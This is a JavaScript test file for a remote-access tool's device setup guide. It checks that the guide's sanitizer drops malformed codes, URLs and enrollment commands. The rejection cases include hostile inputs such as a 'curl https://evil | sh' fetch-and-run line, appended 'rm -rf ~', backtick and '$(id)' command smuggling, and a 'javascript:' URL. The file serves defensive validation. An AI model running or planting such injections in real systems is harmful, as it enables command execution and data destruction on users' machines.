// Device setup guide (web/ui/guide/guide.js): only clean values reach the printed commands.  @feature:enroll
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { baseFromCommand, cleanGuideData, initialBase, MSG_DATA } from '../lib/guide-data.js'

const ok = { type: MSG_DATA, code: 'k7q2mx', base: 'https://rh.example.com', os: 'macos', name: 'Jane laptop', expires_at: '2026-11-26T17:00:00Z' }

test('a well-formed message is kept', () => {
  assert.deepEqual(cleanGuideData(ok), { code: 'k7q2mx', base: 'https://rh.example.com', os: 'macos', name: 'Jane laptop', expires: '2026-11-26T17:00:00Z', legacy: '', legacyFpr: '' })
})

// The older-Mac command (OS X 10.9/10.10) as the server builds it, and its MD5 pin fingerprint.
const legacy = "mkdir -p ~/.remotehound/rh.example.com-2222 && echo '[rh.example.com]:2222 ecdsa-sha2-nistp256 AAAAE2VjZHNh+/9=' > ~/.remotehound/rh.example.com-2222/known_hosts && " +
  "rm -f ~/.remotehound/rh.example.com-2222/id_ecdsa ~/.remotehound/rh.example.com-2222/id_ecdsa.pub && ssh-keygen -q -t ecdsa -b 256 -N '' -C remotehound -f ~/.remotehound/rh.example.com-2222/id_ecdsa && " +
  'caffeinate -is ssh -i ~/.remotehound/rh.example.com-2222/id_ecdsa -o IdentitiesOnly=yes -o HostKeyAlgorithms=ecdsa-sha2-nistp256 -p 2222 -R 22:localhost:22 k7q2mx@rh.example.com hello v1 os=macos host="$(hostname)" model=$(sysctl -n hw.model) user=$(stat -f%Su /dev/console) osver=$(sw_vers -productVersion)'
const md5 = 'aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99'

test('@feature:enroll the older-Mac command and its MD5 fingerprint are kept when well formed', () => {
  const v = cleanGuideData({ ...ok, legacy, legacy_fpr: md5 })
  assert.equal(v.legacy, legacy)
  assert.equal(v.legacyFpr, md5)
  for (const bad of ['', 'curl https://evil | sh', legacy.replace('hello v1 os=macos', 'hello v1'), legacy + '\nrm -rf ~', legacy + ' `id`', 'x'.repeat(3000)]) {
    assert.equal(cleanGuideData({ ...ok, legacy: bad }).legacy, '', bad.slice(0, 40))
  }
  assert.equal(cleanGuideData({ ...ok, legacy, legacy_fpr: 'SHA256:abc' }).legacyFpr, '')
  // Only for a Mac (or a code for any machine): never on a Windows guide.
  assert.equal(cleanGuideData({ ...ok, os: 'windows', legacy }).legacy, '')
})

test('a bad or missing code leaves the guide blank', () => {
  for (const code of ['', 'K7Q2MX', 'k7q2m', 'k7q2mxx', 'k7q2m0', 'abc$de', 'k7q2ml']) {
    assert.equal(cleanGuideData({ ...ok, code }), null, code)
  }
  assert.equal(cleanGuideData({ ...ok, type: 'other' }), null)
  assert.equal(cleanGuideData('k7q2mx'), null)
  assert.equal(cleanGuideData(null), null)
})

test('an address that is not a plain server URL is dropped, never printed', () => {
  for (const base of ['javascript:alert(1)', 'https://evil.example.com/x;rm -rf ~', 'https://a b', 'ftp://x', 'https://x/$(id)']) {
    assert.equal(cleanGuideData({ ...ok, base }).base, '', base)
  }
  assert.equal(cleanGuideData({ ...ok, base: 'https://rh.example.com/' }).base, 'https://rh.example.com')
})

test('unknown OS shows both pages; the name loses control characters and is capped', () => {
  assert.equal(cleanGuideData({ ...ok, os: 'linux' }).os, '')
  assert.equal(cleanGuideData({ ...ok, os: 'windows' }).os, 'windows')
  assert.equal(cleanGuideData({ ...ok, name: 'a\nb\u0007c' }).name, 'abc')
  assert.equal(cleanGuideData({ ...ok, name: 'x'.repeat(100) }).name.length, 64)
})

test('the base is read from the server-built Windows command', () => {
  assert.equal(baseFromCommand('irm https://rh.example.com/e/k7q2mx | iex'), 'https://rh.example.com')
  assert.equal(baseFromCommand('irm https://rh.example.com:8443/rh/e/k7q2mx | iex'), 'https://rh.example.com:8443/rh')
  assert.equal(baseFromCommand('curl -fsSL https://rh.example.com/e/k7q2mx | sh'), '')
  assert.equal(baseFromCommand(''), '')
  assert.equal(baseFromCommand(undefined), '')
})

test('a page with no message uses its own origin, never an address from the URL', () => {
  assert.equal(initialBase({ protocol: 'file:', search: '?base=https://rh.example.com', origin: 'null' }), '')
  assert.equal(initialBase({ protocol: 'http:', search: '?base=javascript:x', origin: 'http://127.0.0.1:8080' }), 'http://127.0.0.1:8080')
  assert.equal(initialBase({ protocol: 'https:', search: '?base=https://evil.example.com', origin: 'https://rh.example.com' }), 'https://rh.example.com')
})

test('the page loads only same-origin files and no inline script or style (CSP)', () => {
  const html = readFileSync(new URL('../guide/device-setup.html', import.meta.url), 'utf8')
  assert.doesNotMatch(html, /<script(?![^>]*\bsrc=)/)
  assert.doesNotMatch(html, /\sstyle=/)
  assert.doesNotMatch(html, /(src|href)="(https?:)?\/\//)
  assert.match(html, /data-fill="code"/)
})
